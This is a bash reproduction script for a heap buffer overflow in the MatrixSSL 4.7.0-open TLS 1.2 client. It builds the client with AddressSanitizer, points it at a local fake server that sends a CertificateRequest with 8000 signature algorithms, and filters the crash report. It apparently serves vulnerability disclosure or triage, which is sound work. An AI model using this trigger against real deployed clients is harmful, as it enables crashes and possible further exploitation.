#!/bin/bash
# Heap buffer overflow in the TLS 1.2 client via a long supported_signature_algorithms list in CertificateRequest
#   MATRIXSSL_SRC=/path/to/matrixssl-4.7.0-open ./repro.sh
#   WORK=<dir>   optional build directory (default /tmp/mx-poc-07)
#
# A scriptable TLS 1.2 server (fake_server.py) listens on 127.0.0.1 and the example client of the
# MatrixSSL distribution connects to it over a real TCP connection.  The client speaks TLS 1.2 only;
# a run that passes $CAOPT loads the CA of certs/ first, a run that passes $STAPOPT asks the server
# for OCSP stapling.
set -u
HERE=$(cd "$(dirname "$0")" && pwd)
: "${MATRIXSSL_SRC:?set MATRIXSSL_SRC to the MatrixSSL 4.7.0-open source tree}"
WORK=${WORK:-/tmp/mx-poc-07}
"$HERE/build.sh" "$MATRIXSSL_SRC" "$WORK" > /dev/null || { echo "build failed, see $WORK/build.log"; exit 1; }
show() { # the sanitizer report in $1, reduced to stable lines: error, access, location, first frames
        grep -E 'ERROR: AddressSanitizer|^(READ|WRITE) of size|is located|is a wild pointer|The signal is caused by|^    #[0-9]+ 0x[0-9a-f]+ in ' "$1" \
           | sed "s/^==[0-9]*==//; s/ on address 0x[0-9a-f]* at pc .*//; s/ on unknown address 0x[0-9a-f]* (pc .*//; s/ at 0x[0-9a-f]* thread T0//; s/^0x[0-9a-f]* is located/is located/; s/^Address 0x[0-9a-f]* is located/is located/; s/ \[0x[0-9a-f]*,0x[0-9a-f]*)//; s/^Address 0x[0-9a-f]* is a wild pointer inside of access range of size 0x[0-9a-f]*\./Address is a wild pointer/; s#$WORK/src/##g; s# ($WORK/# (#g; s#/tmp/mx-poc-07/##g; s/ (BuildId: [0-9a-f]*)//; s#+0x[0-9a-f]*##; s/^    \(#[0-9]*\) 0x[0-9a-f]* in /    \1 /" \
           | awk '/is located|wild pointer/ { done = 1 } /^    #[0-9]+ / { if (done || $2 == "main" || $2 ~ /^__/ || /asan_interceptors/) next; if (++n > 3) next; sub(/#[0-9]+/, "#" n - 1) } !seen[$0]++'; }
CAOPT="-C $HERE/certs/ca.pem"
STAPOPT="--req-ocsp-stapling"

run() { # label, options of the fake server, options of the client
    local port=$((20000 + RANDOM % 20000))
    echo "== $1"
    timeout 60 python3 -I "$HERE/fake_server.py" --port $port --leaf "$HERE/certs/leaf.pem" --key "$HERE/certs/leaf.key" $2 \
        > "$WORK/server.log" 2>&1 &
    local spid=$!
    sleep 1
    ASAN_OPTIONS=detect_leaks=0 timeout 25 "$WORK/client" $3 -s 127.0.0.1 -p $port -V 3 -n 1 -r 0 \
        > "$WORK/client.log" 2>&1
    echo "client exit status $?"
    wait $spid
    if grep -q 'ERROR: AddressSanitizer' "$WORK/client.log"; then
        show "$WORK/client.log"
    else
        grep -E '^(SUCCESS: Validated|FAIL:|handshake|.*bytes received)' "$WORK/client.log" | grep -v ' usec' | head -1 \
            || tail -3 "$WORK/client.log" | cut -c1-200
    fi
    echo
}
run "control: the handshake continues" "--sig-algs 32" "$CAOPT"
run "a CertificateRequest with 8000 signature algorithms" "--sig-algs 8000" "$CAOPT"

